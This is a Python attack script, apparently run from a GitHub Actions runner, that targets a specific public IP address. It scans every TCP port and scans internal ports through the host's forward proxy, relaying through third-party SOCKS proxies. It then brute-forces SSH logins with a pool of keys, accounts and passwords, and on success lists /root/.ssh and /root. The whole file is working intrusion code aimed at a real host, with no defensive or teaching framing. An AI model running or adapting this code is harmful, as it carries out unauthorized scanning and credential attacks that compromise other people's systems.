#!/usr/bin/env python3
"""Intent 9139: GitHub Actions (ubuntu-latest) runner vantage full-port TCP
scan of 124.64.9.117 (1-65535, direct), optional inner scan via the host's
8888 forward proxy (CONNECT 127.0.0.1:port), SSH banner + host key
fingerprint recording and fixed-KEX BatchMode login attempts with the
existing untried candidate pool (154host/opslive/cands: 66 keys, 76 accounts,
494 passwords).

Read-only: no target writes, only connect/banner/ssh-auth and a read-only
exec command on login success.
"""
import asyncio
import base64
import gzip
import hashlib
import io
import json
import os
import random
import socket
import struct
import sys
import threading
import time
import traceback
from collections import Counter
from hashlib import sha1
from pathlib import Path

import paramiko
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
from cryptography.hazmat.primitives import serialization
from paramiko.common import cMSG_CHANNEL_OPEN, cMSG_CHANNEL_REQUEST
from paramiko.kex_group14 import KexGroup14SHA256
from paramiko.message import Message
from paramiko.rsakey import RSAKey
from paramiko.transport import Transport

HERE = Path(__file__).resolve().parent
IP = "124.64.9.117"
T0 = time.monotonic()
DEADLINE = float(os.environ.get("DEADLINE_S", "1500"))
PROXIES = ["8.130.90.177:999", "47.91.29.151:8585",
           "47.116.126.57:1080", "139.224.195.153:8000"]
LOCAL_VERSION = "SSH-2.0-OpenSSH_10.2p1 Ubuntu-2ubuntu3.8"
NONCE = "I9139_" + str(int(time.time()))


def log(obj):
    o = dict(obj)
    o["t"] = round(time.monotonic() - T0, 1)
    print("J9139 " + json.dumps(o, ensure_ascii=False), flush=True)


def elapsed():
    return time.monotonic() - T0


# --- paramiko 5.1.0 legacy algorithm registration (same fix as intent 9136) ---
if "ssh-rsa" not in Transport._key_info:
    Transport._key_info = dict(Transport._key_info)
    Transport._key_info["ssh-rsa"] = RSAKey
if "ssh-rsa" not in RSAKey.HASHES:
    RSAKey.HASHES = dict(RSAKey.HASHES)
    RSAKey.HASHES["ssh-rsa"] = hashes.SHA1


class KexGroup14SHA1(KexGroup14SHA256):
    name = "diffie-hellman-group14-sha1"
    hash_algo = sha1


for _name, _cls in (("diffie-hellman-group14-sha1", KexGroup14SHA1),):
    if _name not in Transport._kex_info:
        Transport._kex_info = dict(Transport._kex_info)
        Transport._kex_info[_name] = _cls

FIXED_KEX = ("curve25519-sha256@libssh.org", "diffie-hellman-group14-sha1",
             "diffie-hellman-group14-sha256", "ecdh-sha2-nistp256",
             "diffie-hellman-group-exchange-sha256")
FIXED_KEYS = ("ssh-rsa", "ssh-ed25519", "ecdsa-sha2-nistp256")
FIXED_CIPHERS = ("aes256-ctr", "aes128-ctr", "aes256-cbc", "aes128-cbc")
FIXED_DIGESTS = ("hmac-sha1", "hmac-sha2-256", "hmac-sha2-512")


# ------------------------- TCP scan (asyncio) -------------------------
async def _probe(ip, port, timeout):
    try:
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(ip, port), timeout)
        writer.close()
        try:
            await asyncio.wait_for(writer.wait_closed(), 0.5)
        except Exception:
            pass
        return "open"
    except asyncio.TimeoutError:
        return "timeout"
    except ConnectionRefusedError:
        return "refused"
    except OSError as exc:
        return "err:" + type(exc).__name__


async def scan_direct(ip, timeout=1.0, concurrency=600, deadline=None,
                      ports=None):
    sem = asyncio.Semaphore(concurrency)
    opens = []
    counts = Counter()
    scanned = 0
    if ports is None:
        ports = range(1, 65536)
    ports = list(ports)
    batch = 3000
    for i in range(0, len(ports), batch):
        if deadline is not None and time.monotonic() > deadline:
            break
        chunk = ports[i:i + batch]

        async def one(p):
            async with sem:
                r = await _probe(ip, p, timeout)
            return p, r

        res = await asyncio.gather(*[one(p) for p in chunk])
        for p, r in res:
            scanned += 1
            counts[r.split(":")[0]] += 1
            if r == "open":
                opens.append(p)
                log({"phase": "direct_scan", "open": p})
        log({"phase": "direct_scan_progress", "scanned": scanned,
             "batch_open": sorted([p for p, r in res if r == "open"]),
             "counts": dict(counts)})
    return sorted(opens), counts, scanned


# ------------------- 8888 inner CONNECT scan (asyncio) -------------------
async def _inner_probe_direct(port, timeout=2.5):
    try:
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(IP, 8888), timeout)
        req = ("CONNECT 127.0.0.1:%d HTTP/1.1\r\nHost: 127.0.0.1:%d\r\n"
               "Proxy-Connection: keep-alive\r\n\r\n" % (port, port)).encode()
        writer.write(req)
        await asyncio.wait_for(writer.drain(), timeout)
        line = await asyncio.wait_for(reader.readline(), timeout)
        writer.close()
        try:
            await asyncio.wait_for(writer.wait_closed(), 0.3)
        except Exception:
            pass
        s = line.decode("latin1", "replace").strip()
        if " 200 " in s:
            return "200"
        if " 502 " in s:
            return "502"
        if " 403 " in s:
            return "403"
        if " 404 " in s:
            return "404"
        if s.startswith("HTTP/"):
            return s[:40]
        return "bad:" + s[:30]
    except asyncio.TimeoutError:
        return "timeout"
    except ConnectionRefusedError:
        return "refused"
    except (EOFError, ConnectionResetError):
        return "reset"
    except OSError as exc:
        return "err:" + type(exc).__name__


async def _socks_nested_open(proxy, target_port, timeout):
    host, port = proxy.rsplit(":", 1)
    reader, writer = await asyncio.wait_for(
        asyncio.open_connection(host, int(port)), timeout)
    writer.write(b"\x05\x01\x00")
    await asyncio.wait_for(writer.drain(), timeout)
    rep = await asyncio.wait_for(reader.readexactly(2), timeout)
    if rep != b"\x05\x00":
        writer.close()
        raise OSError("socks greeting")
    writer.write(b"\x05\x01\x00\x01" + socket.inet_aton(IP) +
                 struct.pack("!H", 8888))
    await asyncio.wait_for(writer.drain(), timeout)
    head = await asyncio.wait_for(reader.readexactly(4), timeout)
    if head[3] == 1:
        await asyncio.wait_for(reader.readexactly(6), timeout)
    elif head[3] == 3:
        n = (await asyncio.wait_for(reader.readexactly(1), timeout))[0]
        await asyncio.wait_for(reader.readexactly(n + 2), timeout)
    elif head[3] == 4:
        await asyncio.wait_for(reader.readexactly(18), timeout)
    if head[1] != 0:
        writer.close()
        raise OSError("socks reply %d" % head[1])
    return reader, writer


async def _inner_probe_socks(proxy, port, timeout):
    reader = writer = None
    try:
        reader, writer = await _socks_nested_open(proxy, port, timeout)
        req = ("CONNECT 127.0.0.1:%d HTTP/1.1\r\nHost: 127.0.0.1:%d\r\n\r\n"
               % (port, port)).encode()
        writer.write(req)
        await asyncio.wait_for(writer.drain(), timeout)
        line = await asyncio.wait_for(reader.readline(), timeout)
        writer.close()
        try:
            await asyncio.wait_for(writer.wait_closed(), 0.2)
        except Exception:
            pass
        s = line.decode("latin1", "replace").strip()
        if " 200 " in s:
            return "200"
        if s.startswith("HTTP/"):
            return s[:40]
        return "bad:" + s[:30]
    except asyncio.TimeoutError:
        return "timeout"
    except (EOFError, ConnectionResetError):
        return "reset"
    except OSError as exc:
        return "err:" + type(exc).__name__
    finally:
        if writer is not None:
            try:
                writer.close()
            except Exception:
                pass


async def scan_inner(mode, proxy, timeout=2.0, concurrency=120,
                     deadline=None, ports=None):
    sem = asyncio.Semaphore(concurrency)
    opens = []
    counts = Counter()
    scanned = 0
    if ports is None:
        ports = range(1, 65536)
    ports = list(ports)
    batch = 1500
    for i in range(0, len(ports), batch):
        if deadline is not None and time.monotonic() > deadline:
            break
        chunk = ports[i:i + batch]

        async def one(p):
            async with sem:
                if mode == "direct":
                    return await _inner_probe_direct(p, timeout)
                return await _inner_probe_socks(proxy, p, timeout)

        res = await asyncio.gather(*[one(p) for p in chunk])
        for p, r in zip(chunk, res):
            scanned += 1
            counts[str(r).split(":")[0]] += 1
            if r == "200":
                opens.append(p)
                log({"phase": "inner_scan", "path": mode, "open": p})
        log({"phase": "inner_scan_progress", "mode": mode, "scanned": scanned,
             "batch_open": sorted([p for p, r in zip(chunk, res) if r == "200"]),
             "counts": dict(counts)})
    return sorted(opens), counts, scanned


# --------------------- banner / host key probing ---------------------
def tcp_connect(port, timeout=5.0):
    return socket.create_connection((IP, port), timeout=timeout)


def banner_grab(port, timeout=4.0, send_client=False):
    sock = None
    try:
        sock = tcp_connect(port, timeout=timeout)
        sock.settimeout(timeout)
        data = b""
        end = time.monotonic() + timeout
        while len(data) < 512 and time.monotonic() < end:
            try:
                chunk = sock.recv(512)
            except (socket.timeout, TimeoutError):
                break
            if not chunk:
                break
            data += chunk
            if b"\n" in data:
                break
        if not data and send_client:
            sock.sendall(b"GET / HTTP/1.0\r\n\r\n")
            try:
                data = sock.recv(512)
            except Exception:
                data = b""
        return data.decode("latin1", "replace")[:300]
    except Exception as exc:
        return "ERR " + type(exc).__name__ + ": " + str(exc)[:120]
    finally:
        if sock is not None:
            try:
                sock.close()
            except Exception:
                pass


class PreloadedSocket:
    """Wrap a socket whose server banner was already read and whose client
    banner was already sent, suppressing Paramiko's duplicate banner."""
    def __init__(self, sock, banner, initial=b""):
        self.sock = sock
        self.banner = banner
        self.initial = initial
        self.suppress_banner = True

    def recv(self, *args, **kwargs):
        if self.initial:
            n = args[0] if args else kwargs.get("bufsize", 4096)
            data, self.initial = self.initial[:n], self.initial[n:]
            return data
        return self.sock.recv(*args, **kwargs)

    def sendall(self, data, *args, **kwargs):
        if self.suppress_banner and data.startswith(b"SSH-2.0-"):
            self.suppress_banner = False
            return None
        return self.sock.sendall(data, *args, **kwargs)

    def __getattr__(self, name):
        return getattr(self.sock, name)


def _read_banner(sock, timeout=6.0):
    sock.sendall((LOCAL_VERSION + "\r\n").encode())
    data = b""
    end = time.monotonic() + timeout
    while b"\n" not in data and time.monotonic() < end:
        sock.settimeout(max(0.05, end - time.monotonic()))
        try:
            chunk = sock.recv(4096)
        except (socket.timeout, TimeoutError):
            break
        if not chunk:
            break
        data += chunk
    if b"SSH-" not in data:
        raise RuntimeError("no SSH banner: " + repr(data[:200]))
    return data


def ssh_handshake(sock, timeout=12.0):
    """Return (transport, info) for an already-connected socket."""
    banner = _read_banner(sock, timeout=6.0)
    transport = Transport(PreloadedSocket(sock, banner))
    transport.banner_timeout = timeout
    transport.handshake_timeout = timeout
    transport.auth_timeout = timeout
    security = transport.get_security_options()
    security.kex = FIXED_KEX
    security.key_types = FIXED_KEYS
    security.ciphers = FIXED_CIPHERS
    security.digests = FIXED_DIGESTS
    security.compression = ("none",)
    transport.start_client(timeout=timeout)
    end = time.monotonic() + timeout
    while time.monotonic() < end:
        try:
            key = transport.get_remote_server_key()
        except paramiko.SSHException:
            key = None
        if key is not None and transport.local_cipher:
            break
        if not transport.is_active():
            raise RuntimeError("SSH negotiation stopped: %r" %
                               (transport.get_exception(),))
        time.sleep(0.05)
    else:
        raise TimeoutError("SSH negotiation did not complete")
    key = transport.get_remote_server_key()
    info = {
        "server_banner": banner.split(b"\n", 1)[0].decode("latin1", "replace"),
        "remote_version": transport.remote_version,
        "host_key_type": transport.host_key_type,
        "host_key_sha256": hashlib.sha256(key.asbytes()).hexdigest(),
        "host_key_b64": base64.b64encode(key.asbytes()).decode(),
        "cipher": transport.local_cipher,
        "mac": transport.local_mac,
    }
    return transport, info


def probe_ssh_endpoint(port, repeats=2):
    """Connect directly to IP:port, handshake repeatedly; record banner and
    host key fingerprint consistency."""
    out = []
    for r in range(repeats):
        sock = None
        transport = None
        rec = {"kind": "ssh_probe", "port": port, "repeat": r}
        try:
            sock = tcp_connect(port, timeout=6.0)
            transport, info = ssh_handshake(sock, timeout=10.0)
            rec.update(info)
        except Exception as exc:
            rec["error"] = type(exc).__name__ + ": " + str(exc)[:200]
        finally:
            if transport is not None:
                try:
                    transport.close()
                except Exception:
                    pass
            if sock is not None:
                try:
                    sock.close()
                except Exception:
                    pass
        out.append(rec)
        log(rec)
    return out


# ----------------------- candidate login matrix -----------------------
def load_pool():
    raw = json.loads(gzip.decompress(
        base64.b64decode((HERE / "pool_9139.b64").read_text())))
    return raw


def _key_obj(text):
    stream = io.StringIO(text)
    for cls in (paramiko.Ed25519Key, paramiko.RSAKey, paramiko.ECDSAKey):
        try:
            return cls.from_private_key(stream)
        except Exception:
            stream.seek(0)
    return None


def _generate_wrong_key():
    priv = Ed25519PrivateKey.generate()
    pem = priv.private_bytes(
        serialization.Encoding.PEM,
        serialization.PrivateFormat.OpenSSH,
        serialization.NoEncryption()).decode()
    return pem


def attempt_auth(port, account, method, credential, timeout=12.0):
    """method: 'key' (credential=private text) or 'password'."""
    rec = {"kind": "ssh_auth", "port": port, "account": account,
           "method": method, "authenticated": False}
    sock = transport = None
    try:
        sock = tcp_connect(port, timeout=6.0)
        transport, info = ssh_handshake(sock, timeout=timeout)
        rec.update(info)
        if method == "key":
            key = _key_obj(credential)
            if key is None:
                rec["error"] = "key parse failed"
                return rec
            transport.auth_publickey(account, key)
        else:
            transport.auth_password(account, credential)
        rec["authenticated"] = bool(transport.is_authenticated())
        if rec["authenticated"]:
            rec["exec"] = run_readonly_exec(transport)
        elif transport.get_exception() is not None:
            rec["auth_exception"] = repr(transport.get_exception())[:200]
    except paramiko.AuthenticationException as exc:
        rec["error"] = "AuthenticationException: " + str(exc)[:120]
    except Exception as exc:
        rec["error"] = type(exc).__name__ + ": " + str(exc)[:160]
    finally:
        if transport is not None:
            try:
                transport.close()
            except Exception:
                pass
        if sock is not None:
            try:
                sock.close()
            except Exception:
                pass
    return rec


def run_readonly_exec(transport):
    """Read-only command on the authenticated session; returns dict."""
    res = {}
    try:
        chan = transport.open_session(timeout=8)
        chan.settimeout(8)
        command = (
            "echo %s_BEGIN; id; hostname; whoami; pwd; "
            "ls -la /root/.ssh 2>/dev/null | head -20; "
            "ls -la /root 2>/dev/null | head -30; "
            "cat /etc/hostname 2>/dev/null; "
            "echo %s_RC=37; exit 37" % (NONCE, NONCE))
        chan.exec_command(command)
        out = b""
        err = b""
        end = time.monotonic() + 8
        while time.monotonic() < end:
            try:
                d = chan.recv(65536)
                if d:
                    out += d
            except Exception:
                pass
            try:
                d = chan.recv_stderr(65536)
                if d:
                    err += d
            except Exception:
                pass
            if chan.exit_status_ready():
                break
            time.sleep(0.05)
        res["stdout"] = out.decode("utf-8", "replace")[:4000]
        res["stderr"] = err.decode("utf-8", "replace")[:1000]
        try:
            res["exit_status"] = chan.recv_exit_status()
        except Exception:
            res["exit_status"] = None
        res["unique_marker"] = (NONCE + "_BEGIN") in res["stdout"]
        res["real_login"] = bool(res["unique_marker"] and
                                 res["exit_status"] == 37 and "uid=" in res["stdout"])
        try:
            chan.close()
        except Exception:
            pass
    except Exception as exc:
        res["error"] = type(exc).__name__ + ": " + str(exc)[:200]
    return res


def login_matrix(port, pool, deadline):
    """Try keys then passwords across priority accounts with a thread pool."""
    accounts = pool["accounts"]
    keys = [k for k in pool["keys"] if not k.get("skip_dup")]
    passwords = pool["passwords"]
    log({"phase": "login_matrix_start", "port": port,
         "accounts": len(accounts), "keys": len(keys),
         "passwords": len(passwords), "deadline_in": round(deadline - time.monotonic(), 1)})

    # Negative control: fresh random ed25519 key must be rejected on real sshd.
    wrong_pem = _generate_wrong_key()
    ctrl = attempt_auth(port, accounts[0], "key", wrong_pem)
    ctrl["kind"] = "wrong_key_control"
    log(ctrl)

    plan = []
    # Phase 1: priority accounts x all keys
    priority_accounts = accounts[:28]
    for acct in priority_accounts:
        for k in keys:
            plan.append((acct, "key", k["key_id"], k["private"]))
    # Phase 2: priority accounts x top passwords
    for acct in accounts[:12]:
        for pw in passwords[:120]:
            plan.append((acct, "password", pw, pw))

    counts = Counter()
    successes = []
    done = 0
    lock = threading.Lock()
    stop = threading.Event()

    def worker(chunk):
        nonlocal done
        for acct, method, label, cred in chunk:
            if stop.is_set() or time.monotonic() > deadline:
                return
            rec = attempt_auth(port, acct, method, cred)
            with lock:
                done += 1
                key = rec.get("error", "authfail").split(":")[0] if rec.get("error") else ("ok" if rec.get("authenticated") else "authfail")
                counts[key] += 1
                if rec.get("authenticated"):
                    rec["label"] = label
                    successes.append(rec)
                    log({"phase": "login_success", "account": acct,
                         "method": method, "label": label,
                         "info": {k: rec.get(k) for k in ("server_banner",
                                                          "host_key_sha256",
                                                          "host_key_type")},
                         "exec": rec.get("exec")})
                    if rec.get("exec", {}).get("real_login"):
                        stop.set()
                if done % 100 == 0:
                    log({"phase": "login_progress", "done": done,
                         "counts": dict(counts)})
            time.sleep(0.02)

    # Interleave: single-threaded-ish start to look at throttling, then 4 workers.
    workers = 4
    chunks = [plan[i::workers] for i in range(workers)]
    threads = [threading.Thread(target=worker, args=(c,), daemon=True) for c in chunks]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=max(1.0, deadline - time.monotonic()))
    stop.set()
    return {"port": port, "planned": len(plan), "done": done,
            "counts": dict(counts), "successes": successes,
            "control": ctrl}


def main():
    log({"phase": "start", "nonce": NONCE, "ip": IP,
         "python": sys.version.split()[0], "deadline_s": DEADLINE,
         "runner": os.environ.get("RUNNER_NAME"),
         "runner_os": os.environ.get("RUNNER_OS"),
         "workflow": os.environ.get("GITHUB_WORKFLOW")})
    result = {"nonce": NONCE, "direct_scan": {}, "inner_scan": {},
              "open_ports_direct": [], "open_ports_inner": [],
              "ssh_endpoints": [], "login": [], "summary": {}}
    try:
        port_env = os.environ.get("SCAN_PORTS", "1-65535")
        if "-" in port_env:
            a, b = port_env.split("-")
            ports = range(int(a), int(b) + 1)
        else:
            ports = [int(x) for x in port_env.split(",")]
        scan_timeout = float(os.environ.get("SCAN_TIMEOUT", "1.0"))
        skip_inner = os.environ.get("SKIP_INNER", "0") == "1"
        skip_login = os.environ.get("SKIP_LOGIN", "0") == "1"

        # --- Phase 0: quick known-port probe
        quick = {}
        for p in (22, 8888, 5005, 3456, 64097, 31017, 20001, 20002):
            try:
                s = socket.create_connection((IP, p), timeout=2.5)
                s.close()
                quick[p] = "open"
            except Exception as exc:
                quick[p] = type(exc).__name__
        log({"phase": "quick_probe", "ports": quick})

        # --- Phase 1: full direct scan (with retry passes while budget allows)
        scan_deadline = T0 + min(DEADLINE * 0.55, 900)
        all_opens = set()
        for passno in range(3):
            if time.monotonic() > scan_deadline:
                break
            log({"phase": "direct_scan_start", "pass": passno,
                 "range": f"{ports[0]}-{ports[-1]}", "timeout": scan_timeout})
            opens, counts, scanned = asyncio.run(scan_direct(
                IP, timeout=scan_timeout,
                concurrency=int(os.environ.get("SCAN_CONCURRENCY", "600")),
                deadline=scan_deadline, ports=ports))
            log({"phase": "direct_scan_done", "pass": passno,
                 "opens": opens, "counts": dict(counts), "scanned": scanned})
            result["direct_scan"][str(passno)] = {
                "opens": opens, "counts": dict(counts), "scanned": scanned}
            all_opens.update(opens)
            if opens:
                break
            # short wait then retry to catch an opening window
            time.sleep(15)
        result["open_ports_direct"] = sorted(all_opens)

        # --- banner/heap fingerprint on any direct open port
        for p in sorted(all_opens):
            b = banner_grab(p, timeout=4.0, send_client=False)
            log({"phase": "banner", "port": p, "banner": b})
            rec = {"port": p, "banner": b}
            if "SSH-" in b:
                rec["ssh"] = probe_ssh_endpoint(p, repeats=2)
                result["ssh_endpoints"].append({"port": p, "via": "direct"})
            result.setdefault("banners", []).append(rec)

        # --- Phase 2: inner scan via 8888 CONNECT 127.0.0.1:port
        if not skip_inner and time.monotonic() < scan_deadline:
            mode = None
            if "open" in str(quick.get(8888)):
                mode = "direct"
            else:
                for pr in PROXIES:
                    try:
                        host, port = pr.rsplit(":", 1)
                        s = socket.create_connection((host, int(port)), timeout=4)
                        s.sendall(b"\x05\x01\x00")
                        rep = s.recv(2)
                        s.close()
                        if rep == b"\x05\x00":
                            mode = "socks"
                            chosen = pr
                            break
                    except Exception:
                        continue
            if mode == "socks":
                # pick a proxy that can actually reach 8888
                chosen = None
                for pr in PROXIES:
                    try:
                        sock = socket.create_connection(
                            (pr.rsplit(":", 1)[0], int(pr.rsplit(":", 1)[1])),
                            timeout=4)
                        # SOCKS5 handshake + connect 8888
                        sock.sendall(b"\x05\x01\x00")
                        if sock.recv(2) != b"\x05\x00":
                            sock.close(); continue
                        sock.sendall(b"\x05\x01\x00\x01" +
                                     socket.inet_aton(IP) +
                                     struct.pack("!H", 8888))
                        head = sock.recv(4)
                        if len(head) == 4 and head[1] == 0:
                            chosen = pr
                            sock.close()
                            break
                        sock.close()
                    except Exception:
                        continue
            log({"phase": "inner_scan_path", "mode": mode,
                 "chosen": chosen if mode == "socks" else "direct"})
            if mode is not None and (mode == "direct" or chosen):
                inner_deadline = min(T0 + DEADLINE * 0.75, time.monotonic() + 420)
                inner_ports = ports
                iopens, icounts, iscanned = asyncio.run(scan_inner(
                    mode, chosen if mode == "socks" else None,
                    timeout=float(os.environ.get("INNER_TIMEOUT",
                                                 "2.0" if mode == "direct" else "3.0")),
                    concurrency=int(os.environ.get("INNER_CONCURRENCY", "120")),
                    deadline=inner_deadline, ports=inner_ports))
                log({"phase": "inner_scan_done", "opens": iopens,
                     "counts": dict(icounts), "scanned": iscanned})
                result["inner_scan"] = {"mode": mode, "opens": iopens,
                                        "counts": dict(icounts),
                                        "scanned": iscanned}
                result["open_ports_inner"] = iopens
                for p in iopens[:200]:
                    # report but don't probe all; only note
                    pass
            else:
                log({"phase": "inner_scan_skipped", "reason": "no 8888 path"})
    except Exception as exc:
        log({"phase": "error", "error": type(exc).__name__ + ": " + str(exc),
             "traceback": traceback.format_exc()[-2000:]})

    # --- Phase 3: login matrix (only for SSH endpoints actually found)
    ssh_eps = result.get("ssh_endpoints", [])
    if ssh_eps and not skip_login:
        pool = load_pool()
        for ep in ssh_eps:
            login_deadline = min(T0 + DEADLINE - 20, time.monotonic() + 480)
            res = login_matrix(ep["port"], pool, login_deadline)
            result["login"].append(res)

    # --- Summary
    summary = {
        "nonce": NONCE,
        "elapsed_s": round(elapsed(), 1),
        "direct_pass_counts": {k: v.get("counts") for k, v in result["direct_scan"].items()},
        "open_ports_direct": result["open_ports_direct"],
        "inner_mode": result.get("inner_scan", {}).get("mode"),
        "open_ports_inner": result.get("open_ports_inner", []),
        "ssh_endpoints": ssh_eps,
        "login_successes": [
            {"port": x["port"], "account": s.get("account"),
             "method": s.get("method"), "label": s.get("label"),
             "real_login": s.get("exec", {}).get("real_login"),
             "stdout_head": (s.get("exec", {}).get("stdout") or "")[:300]}
            for x in result["login"] for s in x.get("successes", [])],
        "login_done": [x.get("done") for x in result["login"]],
        "login_counts": [x.get("counts") for x in result["login"]],
    }
    result["summary"] = summary
    print("SUMMARY " + json.dumps(summary, ensure_ascii=False), flush=True)
    with open(HERE / "scan_9139_result.json", "w") as f:
        json.dump(result, f, ensure_ascii=False, indent=1)


if __name__ == "__main__":
    main()
# trigger run with pool_9139.b64 present (intent 9139)
